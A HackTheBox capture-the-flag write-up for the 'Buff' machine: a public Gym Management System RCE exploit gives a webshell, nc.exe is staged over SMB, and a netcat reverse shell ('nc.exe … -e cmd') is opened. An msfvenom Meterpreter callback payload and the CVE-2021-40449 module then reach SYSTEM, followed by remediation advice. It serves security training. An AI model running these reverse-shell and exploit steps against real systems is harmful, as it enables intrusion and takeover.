# Buff — HackTheBox Writeup

**Platform:** HackTheBox | **Difficulty:** Easy | **Target IP:** 10.129.155.61 | **Attacker IP:** 10.10.15.130

## Machine info

![Buff machine card](images/01-machine-card.png)

## Summary

**Buff** is a HackTheBox machine built around an unauthenticated remote code execution vulnerability in a Gym Management System web application, chained with a privilege escalation vulnerability to reach SYSTEM.

**Attack chain:** Gym Management System Remote Code Execution → Reverse Shell → Win32k Privilege Escalation → SYSTEM

## 1. Reconnaissance

Reconnaissance began with a TCP port scan.

```
nmap -sS -sV -sC -oN scan.txt 10.129.155.61

PORT     STATE SERVICE VERSION
8080/tcp open  http    Apache httpd 2.4.43 ((Win64) OpenSSL/1.1.1g PHP/7.4.6)
| http-open-proxy: Potentially OPEN proxy.
|_Methods supported:CONNECTION
|_http-title: mrb3n's Bro Hut
|_http-server-header: Apache/2.4.43 (Win64) OpenSSL/1.1.1g PHP/7.4.6
```

The only open port led to a web application:

![About Fitness homepage](images/02-website.png)

The page source of `contact.php` identified the specific application:

```
<li>
<b><i>mrb3n's Bro Hut</i></b>
<li>
Made using Gym Management Software 1.0
</ul>
```

The application was identified as `Gym Management System` 1.0, a version with a known unauthenticated remote code execution flaw, exploit-db 48506.

## 2. Remote Code Execution via Gym Management System

Searching `searchsploit` for the identified application surfaced a public exploit:

```
searchsploit Gym Management System 1.0

---------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                    |  Path
---------------------------------------------------------------------------------- ---------------------------------
Gym Management System 1.0 - 'id' SQL Injection (SQLi)                             | php/webapps/48936.txt
Gym Management System 1.0 - Authentication Bypass                                 | php/webapps/48940.txt
Gym Management System 1.0 - Stored Cross-Site Scripting (XSS)                     | php/webapps/48941.txt
Gym Management System 1.0 - Unauthenticated Remote Code Execution (RCE)           | php/webapps/48506.py
---------------------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results
```

The script was copied locally:

```
searchsploit -m php/webapps/48506.py
```

It was reviewed before execution, then run directly against the target, landing a webshell:

![Webshell opened via the Gym Management System exploit](images/03-webshell.png)

## 3. Reverse Shell via netcat

An SMB share was stood up with `impacket-smbserver` to transfer `nc.exe` onto the target. The file was copied from the share through the webshell:

```
C:\xampp\htdocs\gym\upload> copy \\10.10.15.130\share\nc.exe
1 file(s) copied.
```

A directory listing confirmed the binary had landed alongside the webshell itself:

```
C:\xampp\htdocs\gym\upload> dir
 Volume in drive C has no label.
 Volume Serial Number is A22D-49F7

 Directory of C:\xampp\htdocs\gym\upload

21/12/2026  12:42    <DIR>          .
21/12/2026  12:42    <DIR>          ..
21/12/2026  12:40                53 kamehameha.php
21/12/2026  11:36            59,392 nc.exe
               2 File(s)         59,445 bytes
               2 Dir(s)   7,116,709,888 bytes free
```

With `nc.exe` staged, the following command was executed through the webshell to connect back to a `netcat` listener:

```
C:\xampp\htdocs\gym\upload> nc.exe 10.10.15.130 4444 -e cmd
```

The listener caught the incoming connection, landing an interactive shell:

![Reverse shell opened via netcat](images/04-reverse-shell.png)

The target file was present directly on `shaun`'s desktop:

![User target file](images/05-user-flag.png)

## 4. Privilege Escalation via CVE-2021-40449

A more capable session was needed to enumerate and run local privilege escalation modules, so a Meterpreter payload was generated with `msfvenom`:

```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.15.130 LPORT=5555 -f exe -o virus.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 509 bytes
Final size of exe file: 7680 bytes
Saved as: virus.exe
```

From the netcat shell, the payload was copied to the target through the same SMB share:

```
C:\Users\shaun\Desktop>copy \\10.10.15.130\share\virus.exe
1 file(s) copied.
```

A matching listener was configured in Metasploit:

```
msf > use multi/handler
msf exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_tcp
msf exploit(multi/handler) > set lhost 10.10.15.130
msf exploit(multi/handler) > set lport 5555
```

It was executed from the same shell to trigger a callback:

```
C:\Users\shaun\Desktop>virus.exe
```

![Meterpreter session opened via virus.exe](images/06-meterpreter-session.png)

With the session backgrounded, `post/multi/recon/local_exploit_suggester` was run against it to identify local privilege escalation paths:

```
msf exploit(multi/handler) > use local_exploit_suggester
msf post(multi/recon/local_exploit_suggester) > set session 1
msf post(multi/recon/local_exploit_suggester) > exploit
```

```
[*] 10.129.155.61 - Collecting local exploits for x64/windows...
[*] 10.129.155.61 - 268 exploit checks are being tried...
[+] 10.129.155.61 - exploit/multi/persistence/kate_plugin: The target appears to be vulnerable. Kate found but plugin directory could not be located: INFO: Could not find files for the given pattern(s).
[+] 10.129.155.61 - exploit/windows/local/bypassuac_comhijack: The target appears to be vulnerable. Windows 10 version 1803 appears vulnerable
[+] 10.129.155.61 - exploit/windows/local/bypassuac_dotnet_profiler: The target appears to be vulnerable. Target appears vulnerable
[+] 10.129.155.61 - exploit/windows/local/bypassuac_fodhelper: The target appears to be vulnerable. Version Windows 10 version 1803 appears vulnerable
[+] 10.129.155.61 - exploit/windows/local/bypassuac_sdclt: The target appears to be vulnerable. Version Windows 10 version 1803 appears vulnerable
[+] 10.129.155.61 - exploit/windows/local/bypassuac_sluihijack: The target appears to be vulnerable. Version Windows 10 version 1803 appears vulnerable
[+] 10.129.155.61 - exploit/windows/local/cve_2020_1048_printerdemon: The target appears to be vulnerable. Version Windows 10 version 1803 appears vulnerable
[+] 10.129.155.61 - exploit/windows/local/cve_2020_1337_printerdemon: The target appears to be vulnerable. Version Windows 10 version 1803 appears vulnerable
[+] 10.129.155.61 - exploit/windows/local/cve_2020_17136: The target appears to be vulnerable. A vulnerable Windows 10 v1803 build was detected!
[+] 10.129.155.61 - exploit/windows/local/cve_2021_40449: The target appears to be vulnerable. Vulnerable Windows 10 v1803 build detected!
[+] 10.129.155.61 - exploit/windows/local/cve_2022_21882_win32k: The target appears to be vulnerable. Version Windows 10 version 1803 appears vulnerable
[+] 10.129.155.61 - exploit/windows/local/cve_2022_21999_spoolfool_privesc: The target appears to be vulnerable. Version Windows 10 version 1803 appears vulnerable
[+] 10.129.155.61 - exploit/windows/local/cve_2024_35250_ks_driver: The target appears to be vulnerable. ks.sys is present, Windows Version detected: Windows 10 version 1803
[+] 10.129.155.61 - exploit/windows/local/ms16_032_secondary_logon_handle_privesc: The service is running, but could not be validated. Windows session with multiple CPU cores detected
[+] 10.129.155.61 - exploit/windows/local/tokenmagic: The target appears to be vulnerable. Version Windows 10 version 1803 appears vulnerable
[+] 10.129.155.61 - exploit/windows/persistence/bits: The target is vulnerable. Likely exploitable
[+] 10.129.155.61 - exploit/windows/persistence/powershell_profile: The target appears to be vulnerable. Powershell execution policy for CurrentUser (Undefined), will attempt to override
[+] 10.129.155.61 - exploit/windows/persistence/registry_userinit: The target is vulnerable. Registry likely exploitable
[+] 10.129.155.61 - exploit/windows/persistence/service_for_user/lock_unlock: The target appears to be vulnerable. Target is likely exploitable
[+] 10.129.155.61 - exploit/windows/persistence/service_for_user/logon: The target appears to be vulnerable. Target is likely exploitable
[+] 10.129.155.61 - exploit/windows/persistence/service_for_user/schedule: The target appears to be vulnerable. Target is likely exploitable
[+] 10.129.155.61 - exploit/windows/persistence/startup_folder: The target appears to be vulnerable. Likely exploitable
```

The `exploit/windows/local/cve_2021_40449` module was selected and configured against the session:

```
msf post(multi/recon/local_exploit_suggester) > use exploit/windows/local/cve_2021_40449
msf exploit(windows/local/cve_2021_40449) > set session 1
msf exploit(windows/local/cve_2021_40449) > set lhost 10.10.15.130
msf exploit(windows/local/cve_2021_40449) > set lport 6666
```

![Meterpreter session opened via CVE-2021-40449](images/07-privilege-escalation.png)

`SYSTEM` privileges were confirmed directly:

```
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

A native shell was opened next to reach the file system directly:

```
meterpreter > shell
Process 1088 created.
Channel 1 created.
Microsoft Windows [Version 10.0.17134.1610]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Windows\system32>
```

The target file was present directly on `Administrator`'s desktop:

![Root target file](images/08-root-flag.png)

## Root Cause & Remediation

| Issue | Fix |
|---|---|
| Unauthenticated remote code execution in the `Gym Management System` upload functionality, exploitable via the public exploit-db 48506 script | Upgrade or replace the `Gym Management System` installation and restrict upload functionality to authenticated, sanitized requests |
| Unpatched Windows 10 1803 kernel vulnerable to CVE-2021-40449, allowing privilege escalation to `SYSTEM` | Apply the Windows security updates addressing CVE-2021-40449 |
